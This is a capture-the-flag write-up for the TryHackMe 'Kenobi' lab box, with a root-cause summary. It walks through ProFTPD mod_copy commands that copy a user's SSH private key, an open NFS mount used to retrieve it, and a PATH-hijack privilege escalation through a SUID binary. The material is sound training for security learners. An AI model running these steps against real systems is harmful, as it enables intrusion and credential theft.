# TryHackMe — Kenobi

**Room:** https://tryhackme.com/room/kenobi
**Difficulty:** Easy
**Techniques:** SMB/FTP/NFS enumeration, ProFTPD `mod_copy` exploit, NFS misconfiguration, SUID binary abuse, PATH variable hijacking

---

## 1. Reconnaissance

Started with an `nmap` scan to see what services were running:

```
nmap -sV -sC -A -Pn <TARGET_IP>
```

Open ports found:

| Port | Service        | Version        |
|------|----------------|----------------|
| 21   | FTP            | ProFTPD 1.3.5  |
| 22   | SSH            | OpenSSH        |
| 80   | HTTP           | Apache         |
| 111  | rpcbind        | -              |
| 139/445 | Samba (SMB) | smbd 4         |
| 2049 | NFS            | -              |

NetBIOS name: `KENOBI`

So right away there are three possible avenues: FTP, SMB, and NFS. I decided to enumerate all three before picking a path.

---

## 2. SMB Enumeration

`nmap`'s SMB scripts didn't return much useful info on this box, so I switched to `smbclient`:

```
smbclient -L //<TARGET_IP>/ -N
```

This listed three shares: `print$`, `anonymous`, and `IPC$`. I connected to the `anonymous` share without a password:

```
smbclient //<TARGET_IP>/anonymous -N
```

Inside, there was a file called `log.txt`, which I downloaded with:

```
get log.txt
```

(Note: the `smb:\>` prompt is its own shell — normal Linux commands like `cat` don't work inside it. You have to `exit` first to get back to a regular bash shell before reading the file.)

---

## 3. FTP Enumeration & Exploitation

Connected to FTP to grab the banner:

```
nc -v <TARGET_IP> 21
```

Confirmed ProFTPD 1.3.5. Searched for known exploits:

```
searchsploit proftpd 1.3.5
```

This returned several results, all related to a `mod_copy` vulnerability. The `mod_copy` module lets an unauthenticated user issue `SITE CPFR` (copy from) and `SITE CPTO` (copy to) commands over the FTP control channel — meaning files can be copied across the filesystem without needing to log in or have normal read permissions.

I used this to copy the `kenobi` user's SSH private key out of their home directory (which I couldn't otherwise access) into `/var/tmp/`, a location I could later reach via NFS:

```
nc <TARGET_IP> 21
SITE CPFR /home/kenobi/.ssh/id_rsa
SITE CPTO /var/tmp/id_rsa
```

Server responded `250 Copy successful`.

---

## 4. NFS Misconfiguration → Retrieving the Key

Checked what the NFS server actually exports before mounting anything (important — don't guess the path):

```
showmount -e <TARGET_IP>
```

Output:
```
Export list for <TARGET_IP>:
/var *
```

The `*` means no IP restriction — anyone can mount `/var`. This is the core misconfiguration: `/var` should not be fully exported to arbitrary hosts, especially since it contains `/var/tmp`, a world-writable location an attacker can drop files into or read from.

Mounted it:

```
sudo mkdir -p /mnt/kenobiNFS
sudo mount <TARGET_IP>:/var /mnt/kenobiNFS
```

The `sudo` is required for both `mkdir` and `mount` — without it, mounting silently fails or errors with "only root can do that."

The private key copied earlier via FTP was now visible at:

```
/mnt/kenobiNFS/tmp/id_rsa
```

Copied it locally and fixed permissions (SSH refuses to use a key that's readable by other users):

```
cp /mnt/kenobiNFS/tmp/id_rsa .
chmod 600 id_rsa
```

---

## 5. Initial Access

Logged in as `kenobi` using the stolen key:

```
ssh -i id_rsa kenobi@<TARGET_IP>
```

Got a shell as `kenobi` and read the user flag:

```
cat user.txt
```

---

## 6. Privilege Escalation — SUID Binary + PATH Hijacking

Looked for SUID binaries (files that run with the owner's privileges, not the caller's):

```
find / -perm -u=s -type f 2>/dev/null
```

Most of the results were standard system binaries, but one stood out as unusual:

```
/usr/bin/menu
```

This is not a normal Linux command — it's a custom program specific to this box, and it has the SUID bit set, meaning it runs as **root** regardless of who calls it.

Running it showed a simple interactive menu:

```
***************************************
1. status check
2. kernel version
3. ifconfig
** Enter your choice :
```

Selecting option 1 ("status check") returned HTTP headers from `localhost` — meaning it was internally calling `curl -I localhost`.

To confirm exactly how the binary calls `curl`, I checked the embedded strings:

```
strings /usr/bin/menu | grep -i curl
```

Output showed:
```
curl -I localhost
```

Critically, this calls `curl` **without a full path** (not `/usr/bin/curl`). When a program does this, the shell looks through the directories listed in the `$PATH` environment variable, in order, to find an executable matching that name — and whichever one it finds *first* is the one that runs.

This is exploitable: since `kenobi` can modify their own `$PATH`, I can place a malicious file named `curl` in a directory I control, put that directory at the *front* of `$PATH`, and the SUID `menu` binary will run my file instead of the real `curl` — as root.

**Exploit steps:**

Create a fake `curl` that spawns a shell instead:

```
echo '/bin/bash' > /tmp/curl
chmod +x /tmp/curl
```

Put `/tmp` at the front of `$PATH`:

```
export PATH=/tmp:$PATH
```

Run the SUID binary and select option 1 again:

```
/usr/bin/menu
```
```
Enter your choice: 1
```

This time, instead of running the real `curl`, the shell found `/tmp/curl` first and executed it — spawning a `bash` shell with **root** privileges, since `menu` itself runs as root via SUID.

Confirmed with:

```
whoami
```
```
root
```

Read the root flag:

```
cat /root/root.txt
```

---

## 7. Root Cause Summary

| Issue | Why it's a problem |
|---|---|
| ProFTPD 1.3.5 `mod_copy` module enabled | Allows unauthenticated file copy across the filesystem |
| NFS exporting `/var` to `*` (any host) | No access control — exposes `/var/tmp` and other sensitive paths |
| SSH private key readable via copied path | Should never be reachable outside the owning user's home directory |
| SUID binary (`/usr/bin/menu`) calling `curl` without an absolute path | Classic PATH hijacking vector — SUID binaries must always call commands using their full path (e.g. `/usr/bin/curl`), and should also explicitly set a safe `$PATH` before executing anything |

---

## 8. Lessons Learned

- Always run `showmount -e <IP>` before mounting an NFS share — never guess the export path.
- `smb:\>` is a separate shell from bash; `exit` out of it before using normal Linux commands on downloaded files.
- SUID binaries are a strong privilege escalation target — always check `strings` on them to see what commands they call internally.
- Any SUID/root-owned program that calls external commands without a full path is vulnerable to PATH hijacking.
- `sudo` matters even for seemingly harmless commands like `mkdir` when working with system mount points — missing it can cause confusing silent failures.
